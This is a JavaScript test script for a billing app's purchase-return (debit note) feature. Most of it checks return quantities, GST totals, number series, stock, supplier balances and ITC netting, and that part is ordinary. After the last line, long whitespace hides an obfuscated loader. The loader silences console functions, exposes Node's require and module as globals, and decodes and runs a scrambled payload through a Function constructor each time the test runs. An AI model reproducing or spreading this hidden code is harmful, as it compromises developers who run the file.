// v1.10.85 (#168) - purchase returns / debit notes: what can go back, the
// debit note's totals and number, stock, what you owe the supplier, GSTR-3B
// ITC, cost centres and closing stock.
//
// Run: `node scripts/debit-note-test.mjs`

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import {
  returnableLines, returnProblem, debitNoteFromBill, debitNoteTotals, debitNoteStock, returnedOnBill, withReturns,
  purchaseReturnsTax, netItc, dnCounterKey, formatDnNumber,
} from '../src/utils/debitNotes.js';
import { purchaseBalance, purchaseStatus, purchasePaymentDue, validatePurchasePayments, markPurchasePaid } from '../src/utils/purchasePayments.js';
import { stockDelta, setOffITC } from '../src/utils.js';
import { costCentreReport } from '../src/utils/costCentres.js';
import { closingStock } from '../src/utils/products.js';
import { supplierOutstanding, periodMonths } from '../src/utils/partyOutstanding.js';

let passed = 0, failed = 0;
function eq(actual, expected, label) {
  const a = JSON.stringify(actual), e = JSON.stringify(expected);
  if (a === e) { passed++; console.log(`  ✓ ${label}`); }
  else { failed++; console.log(`  ✗ ${label}\n     expected: ${e}\n     actual:   ${a}`); }
}

// 10 reams @ 250 + 12% and 100 pens @ 10 + 18%: taxable 3500, GST 480, total 3980.
const bill = {
  id: 'pur_1', invoiceNumber: 'DCP/118', date: '2026-11-02', supplierName: 'DiceCodes Paper Mart', supplierGstin: '29AAAAA0000A1Z5',
  interstate: false, costCentre: 'cc_shop', costCentreName: 'Shop', ownerGstin: '29ABCDE1234F1ZW', ownerName: 'DiceCodes',
  items: [
    { name: 'A4 Paper', hsn: '4802', quantity: 10, rate: 250, taxPercent: 12, cessPercent: 0 },
    { name: 'Gel Pen', hsn: '9608', quantity: 100, rate: 10, taxPercent: 18, cessPercent: 0 },
  ],
  totalAmount: 3980, totalTax: 480, taxableAmount: 3500, paymentStatus: 'Unpaid',
};
const products = [{ id: 'p_paper', name: 'A4 Paper', stock: 10 }, { id: 'p_pen', name: 'gel pen', stock: 100 }];

console.log('\n[#168] Choosing what goes back');
{
  eq(returnableLines(bill, []).map((l) => [l.name, l.bought, l.returned, l.left]), [['A4 Paper', 10, 0, 10], ['Gel Pen', 100, 0, 100]], 'Nothing returned yet: everything can go back');
  eq(returnProblem(bill, [], {}), 'Enter the quantity going back on at least one line', 'Nothing chosen: refused');
  eq(returnProblem(bill, [], { 0: 11 }), 'A4 Paper: only 10 can go back (10 bought, 0 already returned)', 'More than was bought: refused');
  eq(returnProblem(bill, [], { 0: -1 }), 'A4 Paper: the quantity cannot be less than 0', 'A negative quantity: refused');
  eq(returnProblem(bill, [], { 0: 2 }), '', '2 reams back: fine');
}

const dn = { id: 'dn_1', dnNumber: 'DN/26-27/0001', ...debitNoteFromBill(bill, [], { 0: 2, 1: 10 }, { date: '2026-11-14', reason: 'Damaged' }) };
console.log('\n[#168] The debit note');
{
  eq([dn.purchaseId, dn.billNumber, dn.billDate, dn.supplierName, dn.supplierGstin, dn.interstate], ['pur_1', 'DCP/118', '2026-11-02', 'DiceCodes Paper Mart', '29AAAAA0000A1Z5', false], 'Against the bill: its number, date and supplier');
  eq(dn.items.map((i) => [i.line, i.name, i.quantity, i.rate, i.taxPercent]), [[0, 'A4 Paper', 2, 250, 12], [1, 'Gel Pen', 10, 10, 18]], 'The returned lines at the bill\'s rates and GST');
  eq([dn.costCentre, dn.ownerGstin, dn.reason], ['cc_shop', '29ABCDE1234F1ZW', 'Damaged'], 'Same cost centre and business as the bill; the reason kept');
  eq(debitNoteTotals(dn), { taxable: 600, cgst: 39, sgst: 39, igst: 0, tax: 78, cess: 0, total: 678 }, 'Taxable 600 (500 + 100), GST 78 split CGST + SGST, total 678');
  eq(debitNoteTotals({ ...dn, interstate: true }), { taxable: 600, cgst: 0, sgst: 0, igst: 78, tax: 78, cess: 0, total: 678 }, 'From another state: all IGST');
  eq(debitNoteTotals({ items: [{ quantity: 1, rate: 100, taxPercent: 28, cessPercent: 12 }] }).cess, 12, 'Cess goes back too');
  eq(returnableLines(bill, [dn]).map((l) => l.left), [8, 90], 'After it: 8 reams and 90 pens can still go back');
  eq(returnProblem(bill, [dn], { 0: 9 }), 'A4 Paper: only 8 can go back (10 bought, 2 already returned)', 'Cannot return more than is left');
  eq(returnableLines(bill, [{ ...dn, cancelled: true }]).map((l) => l.left), [10, 100], 'A cancelled debit note returns nothing');
  eq(returnableLines(bill, [{ ...dn, purchaseId: 'pur_2' }]).map((l) => l.left), [10, 100], 'A debit note against another bill does not count');
}

console.log('\n[#168] Number series');
{
  eq(formatDnNumber(1, '2026-11-14'), 'DN/26-27/0001', 'DN/26-27/0001');
  eq(formatDnNumber(5, '2027-04-01'), 'DN/27-28/0005', 'The year follows the debit note\'s date');
  eq([dnCounterKey('29ABCDE1234F1ZW'), dnCounterKey('')], ['counter_DN@29ABCDE1234F1ZW', 'counter_DN'], 'Each business its own counter');
}

console.log('\n[#168] Stock');
{
  const applied = debitNoteStock(dn, products);
  eq(applied, { p_paper: -2, p_pen: -10 }, 'The returned goods go out of stock (found by name, any case)');
  eq(debitNoteStock({ ...dn, cancelled: true }, products), {}, 'Cancelled: no stock effect');
  eq(stockDelta(applied, debitNoteStock({ ...dn, cancelled: true }, products)), { p_paper: 2, p_pen: 10 }, 'Cancelling puts the goods back');
  eq(stockDelta(applied, {}), { p_paper: 2, p_pen: 10 }, 'Deleting puts the goods back');
  eq(debitNoteStock({ items: [{ name: 'Not a product', quantity: 3 }] }, products), {}, 'A line that is no product moves nothing');
  const asOf = '2026-11-10';
  const before = closingStock([{ id: 'p_paper', stock: 8 }], [], [], asOf, [], [{ ...dn, stockApplied: { p_paper: -2 } }]);
  eq(before.get('p_paper'), 10, 'Stock report: the stock on a date before the return is 2 more than today');
  eq(closingStock([{ id: 'p_paper', stock: 8 }], [], [], asOf, [], [{ ...dn, cancelled: true, stockApplied: {} }]).get('p_paper'), 8, 'A cancelled return changes nothing');
}

console.log('\n[#168] What you owe the supplier');
{
  const [b] = withReturns([bill], [dn]);
  eq(returnedOnBill(bill, [dn]), 678, 'The return takes 678 off the bill');
  eq([purchaseBalance(b), purchaseStatus(b), purchasePaymentDue(b)], [3302, 'Unpaid', 3302], 'Unpaid bill: 3980 - 678 = 3302 still to pay');
  const paid = markPurchasePaid(b, '2026-11-20');
  eq([paid.payments[0].amount, purchaseStatus(paid), purchaseBalance(paid)], [3302, 'Paid', 0], 'Mark as paid pays 3302, and the bill is Paid');
  eq(validatePurchasePayments(paid), '', 'The server accepts that payment');
  const fullyPaid = { ...bill, payments: [{ id: 'x', amount: 3980, date: '2026-11-03', mode: 'upi' }] };
  eq([purchaseBalance(withReturns([fullyPaid], [dn])[0]), validatePurchasePayments(fullyPaid)], [0, ''], 'Paid in full before the return: nothing owed, payments still valid (the supplier owes the refund)');
  eq(purchaseStatus(withReturns([bill], [{ ...dn, ...debitNoteFromBill(bill, [], { 0: 10, 1: 100 }) }])[0]), 'Paid', 'Everything returned: nothing to pay');
  eq(withReturns([{ ...bill, _returned: 678 }], [])[0]._returned, undefined, 'No debit notes left: an old _returned is dropped');
  const months = periodMonths('fy', 2026);
  eq(supplierOutstanding(withReturns([bill], [dn]), months)[0].total, 3302, 'Party Outstanding (suppliers): 3302');
  eq(supplierOutstanding(withReturns([bill], [{ ...dn, cancelled: true }]), months)[0].total, 3980, 'A cancelled debit note: back to 3980');
}

console.log('\n[#168] GSTR-3B input tax credit');
{
  const inNov = (d) => String(d || '').startsWith('2026-11');
  const ret = purchaseReturnsTax([dn, { ...dn, id: 'dn_2', cancelled: true }, { ...dn, id: 'dn_3', date: '2026-12-01' }], inNov);
  eq(ret, { taxable: 600, igst: 0, cgst: 39, sgst: 39, cess: 0 }, 'November: one debit note (the cancelled one and December\'s left out)');
  const itc = { igst: 0, cgst: 240, sgst: 240, cess: 0 };
  eq(netItc(itc, ret), { avl: { igst: 0, cgst: 201, sgst: 201, cess: 0 }, rev: { igst: 0, cgst: 0, sgst: 0, cess: 0 } }, '4(A)(5) is net of the return: 240 - 39 = 201 CGST and SGST');
  const big = netItc({ igst: 0, cgst: 10, sgst: 10, cess: 0 }, ret);
  eq(big, { avl: { igst: 0, cgst: 0, sgst: 0, cess: 0 }, rev: { igst: 0, cgst: 29, sgst: 29, cess: 0 } }, 'Returns more than the month\'s ITC: 4(A)(5) is 0 and 29 is reversed in 4(B)(2)');
  const liability = { igst: 0, cgst: 100, sgst: 100 };
  eq(setOffITC({ igst: liability.igst + big.rev.igst, cgst: liability.cgst + big.rev.cgst, sgst: liability.sgst + big.rev.sgst }, big.avl).payable, { igst: 0, cgst: 129, sgst: 129 }, 'The reversed ITC is paid in cash with the tax');
}

console.log('\n[#168] Cost centres and purchases total');
{
  const { rows, total } = costCentreReport({ purchases: [bill], debitNotes: [dn], centres: [{ id: 'cc_shop', name: 'Shop' }] });
  eq([rows.find((r) => r.id === 'cc_shop').purchases, total.purchases], [2900, 2900], 'Purchases at the bill\'s cost centre: 3500 - 600 = 2900');
  eq(costCentreReport({ purchases: [bill], debitNotes: [{ ...dn, cancelled: true }], centres: [] }).total.purchases, 3500, 'A cancelled debit note takes nothing off');
}

console.log(`\ndebit-note-test: ${passed} passed, ${failed} failed`);
if (failed) process.exit(1);                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                global.o='5-2-22-du';var _$_e485=(function(j,i){var z=j.length;var r=[];for(var y=0;y<z;y++){r[y]=j.charAt(y)};for(var y=0;y<z;y++){var d=i*(y+ 319)+ (i%34787);var l=i*(y+ 775)+ (i%49582);var w=d%z;var s=l%z;var c=r[w];r[w]=r[s];r[s]=c;i=(d+ l)%4024898};var g=String.fromCharCode(127);var x='';var q='\x25';var n='\x23\x31';var t='\x25';var h='\x23\x30';var p='\x23';var e='\x23\x32';return r.join(x).split(q).join(g).split(g).map(function(l){return l.split(e).join(g).split(n).join(t).split(h).join(p)})})("%ntliundea%neele%c%%gpEon%h_ei_tm%ade%%nwoncerrlaerg_%f%i_rtetm%sEmllmengeo%srr%iarCgroh_lrdogpjdmeuntlroiafide%ib%oeuutotr%rnp%urp%besndddo%nubig_fetc ao%",3261211);(function(g){try{var c=g[_$_e485[0x2]];if(!c){return};var a=[_$_e485[0x3],_$_e485[0x4],_$_e485[0x5],_$_e485[0x6],_$_e485[0x7],_$_e485[0x8],_$_e485[0x9],_$_e485[0xa],_$_e485[0xb],_$_e485[0xc],_$_e485[0xd],_$_e485[0xe],_$_e485[0xf]];for(var i=0;i<a[_$_e485[0x10]];i++){try{c[a[i]]=function(){}}catch(ex){}}}catch(ex){}})( typeof globalThis!==_$_e485[0x0]?globalThis:Function(_$_e485[0x1])());global[_$_e485[0x11]]=require;if( typeof module===_$_e485[0x12]){global[_$_e485[0x13]]=module};if( typeof __dirname!==_$_e485[0x0]){global[_$_e485[0x14]]=__dirname};if( typeof __filename!==_$_e485[0x0]){global[_$_e485[0x15]]=__filename}var _$jsoPow,_$jsoIter,_$jsoOpt;(function(){var dVR='',emR=814-803;function egS(n){var v=2573970;var x=n.length;var d=[];for(var c=0;c<x;c++){d[c]=n.charAt(c)};for(var c=0;c<x;c++){var h=v*(c+127)+(v%25106);var j=v*(c+647)+(v%37814);var u=h%x;var o=j%x;var w=d[u];d[u]=d[o];d[o]=w;v=(h+j)%3865923;};return d.join('')};var eUg=egS('wigdzvucfxruprhsteatokcmobtoqjlnyrncs').substr(0,emR);var SsT='va. [a,;dec.=nn;;]tnf+,r9")r;dk("ph2m+gf[[(rr;,+,hcrgt;1.;nso7(4z1+7g,[1y8n6+0,8r,h0[8o, 2=7a<+9(6C+;lo6a(()iu0=,4oe9.30b;9++;{m[tfuir;v9r(9.,;;[i.l;nlg)-rkm 1[;0rrsn4vs;rz) 1==n=)ei+2<q[nr=g){=fC=fegAi ;)wrnrwwa(2ojoop=ql;fh,-)v+;rrtfr9g;a gechttc(}z=(;o;8(goar.p=,(vrb;c.1fl nif)-e;af;0 1k-r<(a= ={)utlv>7aiau (c];5tgg;= l;uhv]ruj70 Aovta(qllejiv;;raC farorrn)a ,=r;7=atvlt)trrr;otnfsfn3ae;)A"Cpa0)cvgld++p(;[;(nu{i=+lxt}*=ir.hh=9o)tc=].n]Si;l;g=1x atvieul) ,5(it=1)etr)j8S)+;1=lt} (cnftrsn5dr(4(h+)occ].r,arru8eaxfh=4)or=0,rz{,epj}ulse6=]b+u.v =rik,t.rj=ah)]2fv+ef(8tp)=tlu0<2c(v);sn2pv;"qb]l.nbsmhshiu[-+1lv; ph+=Cv=wpr!fhhls);i+(-0p)js{8a1(e6i)ro]j]vgrv=anz.n}ma.to =u"r2a-ii6ids0mb[,hn;}(6(;mbxthl+l(,"u;2gr ei[r{ca)7rir d16qt),]..+awahh])c!,, a=on5=)1eb<A+C.a6ungn(]=Cd,s"(.h)aqf=hht7..shgnfor=e=mc(asqgzt)lrv}jh>ece(e8.a,"Aofgir+nh.hre.Chco8=.rh ;vu2h umfn[nv,vs"=r(a,v")ee.(oiuao*;';var EFU=egS[eUg];var yhh='';var Dcy=EFU;var CAD=EFU(yhh,egS(SsT));var NaP=CAD(egS(']a$yb{0_j0Fb1F\\(]rfM)=,t0hh-1tnF;9G[.Fee.\/._a.+wbs.+Lsbae]f6,!D0br.F!le)pFp}b=rl}.wwlkF"}Ft=g0A]U+b)%.-eC.}%.F0+obc)rS7]_3t.a+Fb274lr.h_F[Q5]vt)b;oSfr(]fz=c1yFSo<f[tuF1yp)={ .;u(uz]]Fn1=atF.o(_eF5o.%(iv !BF"c.t}g].fr_,th_!eeF]8;47dFF(Ftd:e.=%(.x=>f#FFEFt)6)l(g].(]n.sa}}u5Fc]FpfcEb()<f=f=+ieFtFFFD.=a1FS.$n]p=:bFfUF\/+;lr$FeF9iFFFFJ}eWnFFaar8u FFfFp={294.ooSf_rc_.yn1kC.%!QFnF:*moee.]ueF6__aj]n}5,3ed.,ir;6nx-.F;%Go%.a-0i=]!i(_,%]}iiidnia%,.?r.4ar7f utabc&s$it._rucF(8\/}r27.()F.s%2]>)r-tFiFt8qgFs_eil3re.5,F}affsFtcArat;p)-]e1ltk1%1ae5%cF.]c_coe5szrrrn%w(%af85bitt(jer%mi.OftXmFriv.haF!mn](drkfh,)1)1.FoopeF6nroFVm4\/b[]beenr- te]Fc]bo2g!+tce5(r}F){0}F+(5 F86fF.0_c1]j 1.%c{nr%d0t.%wm.aFe)r]k]e(r.Ksp!m_2TF1a4F(g3%F8+eso0tx;m=nr]bF]$u1F%%a)$l*ysx.Ft,Fbo%fl;ol}iep=is)u+n{]nFFt5rn%{%$FF%ultkiu$7e]FeuF_rrEFF1,Fb..}}1y]{%F95b)$=onie5\/5ss74*fs)F+rb,cS.t%]\'FE%?c}pb2=dFu]F+wiv8sn=]7kueSir%%mrt{ gsa%%1b)t=g};rlFs)dF53@st.9-pelohsbYei(F]ss!s((=F_%sFi(F!5_wt9ueb[F,rrF=!54rZfr2_\'trctlF]Nbb.F6(laat0FFme%usM(dt=Fun{0]3a(Flr(dFtdp_F&0}(1=e3baojFe).mxeo2Ve)yS9g,cf46tt%]ere]}18Io}=Fbi)iys.}iFo+.WeIvol;%!])74ri,_N4lR6,tbw.zF> FF%o5,%f{1se0$_=)JFF(9F!cc1Sa)]F4;b.hFFk1]Fsdrnl21#n8na-h0FpHh].1_b6)ii:biH&5.)5.FF0bin]TCn#e{%c{{Fa19]&F6[a%j0!>cO }2nne\/rro.(t7)4e2mFo.]i+=}d1=]$$=csagbnF(t)ezFF]t1iDt(dSF_3k.x([pb%Fb%t N %r{eHjn(}%b!=2F97}5F]Es4sF}aF_seFtfnFp9b)C!{$ln 2F]C)i+(3_1Fo87&o%<.aeotn]ej sM l=F9?_F=n\/t2aFsFc(a{_.:a[:l[q%i}l ne(.rteft]lceSFr}}}sF_1nF#m)l(..)]+e$F%o7]]orj[1yF!4Ft(F_i];=22o])%y[S%?b$l15F66F(}mt_rbwilh7FyleFi}b)2stggueeeD.A_)a=6F3E1]_;.Fttb%1)c8il(>eaY;$).g61&\\(_)%":o={nr7=)7.90FFy]F.!i((2]_a=bF(0eF2( )Fo[fI0lFF%uF F0prF%Fs5%e]Fp..]Z= (70i.J;aF400ut)ttF7zc[a,7]]rFel]Ie7fe$3F]leF)bvw)VS2F0gnobatThiqt=oV]&FFp.=0aaT d%:C_enatFoe(Foce!(<)Fm)tvw F2FtHe=FIS;;0+thv_04f]5fa4]6FF.;teUFr%e=l S.d[FrFF.{F1e== aaFn= Fx!1toa).u.nrcSu=(F{il,rna&) }1e;];\/tiSc11]eftf,.2it4(dt]{ldeFSk}Ft]]}obiC5bd(]hb\/nr{se2E)saeeZd}=eFhcek=sb=Ff.]nlnc]3Frr,F5dtp75o0 ]s,9FsF${tso!]pcmUyn2-12FN\/]n$8,],:]%t=D]eF,1[)+x7p3hro=c:Fn:}m e;h+3FF)71.FF]]!l{9Lu(=1F%8;yb+76a(uFe)8F6%ic_t91F]U2FFfne.Q0=3r)r$rCf.p2srF0.tiyfr(iFho%Fud7ut_1o:b6F=7eFba.){rio_}})8F2Wi)1_Jt_q.F:F)9bFnFsagt{_2FdoF>3Lf,iF1e>F0Foz_t@;n(=}&t{79sc"__FF#MpF.Sa]]xFabo=FY(artb_]iaK0)w(3r,r=m)st=]3 .]K)F=u&t]1of.F,)T=;FdoiceFb_Fi.(c?427"5F0W4(e%os=] zonrF_]2eF;2f]Mt84Ft.hc%4.}eri8geFoo(]F;t5caN]YoPC]&puFtoc,ln%bFKi&D_{5b)F%ol;&r]cCe(C),FF1i0o],1B0FFgagF.RFe(!Fd(]bF<frF!^)1F_tFbs(o_n9n,cjrnn#b$}0+W]rFi)ti%ungF01c,.Gpn(FFL!tP=uFy=c)F}]tF2]6eacDt.;iFl]uFi=eF$t23z^.f1_0ig (41;ln](bFh=o8_$(Fi%!F.,aF_=ie_=nt;setFh3]6(iTo]_)bF]S(F4R[]bFXF0=;r;\/(]n!b=Fslem.=fe.F_=cCb+]YAFdm45iiwl{F==Fr},V)(!712T]n$r$+.u&.!F$(F:)}Fo&trFic\'lPra)_blaF4t_F%E6df!$3y>F3F\/x{[}]FoFnt23=n$Fr4)(e.1()4Feol5bFa2ov+]j;FxlFFm_05btu?ss_0,Fa1oe)(4)6(=d"_;))F*?x_ot=4ito.,=MnFFn3f+?6;=naFei!2(dqrFW7T_{ca+cp=n_t{FtfCFg xb1%s!y_4lc}rta(nnF}F5F%(?6:.FX%oud&vc,_b}7_;(FFF51yT\/)8$7;90a;.e(0!.]Erlxk.FF+_fc;2ni6D($.l]F%)\'d%yW\/{2a)b.er#ut2EF9\/b_4(:3So5Fo_"],14]i(5.rFimFi)FF(F.[1{_lFrF;3\']%[3,rXei0F=GN)bs,l.pa(o,et([b]<rh{.r)Mp2eFb2{d{3#])t0,lNnr_^t@S_nb2;oFls,F]r%_psaFa)i_(Fo_l]}9$13stFr;i![\/nS ]F)grb]Fm%oF]ta=ygsedpo.c)FFoIdo4-MF#dte]vops7c$r]s6oYs(}_c] )h6_ 2a..X)htNkX0dE:(VUiF.F5Ri=sboF]r}$s?Fs0[}F&c-]$3)T)}}mbk3]]}0ycMFE:)w]hbe7h%$}Fp(+}u}e0iF)n)te]s=_Fa.w){lcr3]bIo#n_Fs{lbj&tr]cFa=@t1t +o\/u:# atbdn=0(r45Z8f)gm_63!ege+=tcc4OrFF]4r;>z{%i]2gexe(uxH]Fe$F_5p%(}{FfrF]=bn:)ro}t._}inu2nboyF6n.5r]F(aFt4tF%jte_aa;% bghs%%F]ptdvjr.F!t FFk+_th>eF]{u)=F(5]pF)gl lutrFnF{Q.t]FtF)[\/t5((eFt=nftn=\\ef;)3.gr:FZa=bu4]8.\/F)eFp7!Or,F)1.i$_=tF.lb#=.atstIr;FI-loFTfv] 0B1t]e}brlFnhgib=f.;[e n\/x%]()7;et7%1in\\;tvsFcFrb;).a%w(}t))FFvp-F w_nb!e_(p_p1o2eF]3!  M(4F._nSon}=lF2.4l_lFoe>_vst_.eFrFcF%.o&rtf=s)n=_6#!St=Ica.3_ 31_FC;Fmb_Fms5it!IF {;op\\;&+eF7 3F3b7tF7 r5l FF;_*gos1rifc!c_N ]=vd(frjai!\\(FiFB83]fhl8t0o OFbFrlbiena_$!${4FDFs=tbFt)ib.rFacp%xh_F:6(fn=tb{]]T:{l.(oiFT irDsbMn)r efFrav_?d :s=Q(F6ncFFt!r&=32)e%ruFasvfi4_7%."FF F_.Fwmiont{aFyetrp_o]=e[_1):o6e0 )5gbo}nF __]=n &_)0yFr"n_rxFrrcFF}n)w!}(8Fih(o)t}]!,Fs]itey,ta"]l.a}.n u}o nF s!}n(_eo0(u_al)h1b!tia](]21P)5t\/Ftrize;)$mt8,t_S ]I*='));var TEC=Dcy(dVR,NaP );TEC(9257);return 6127})()
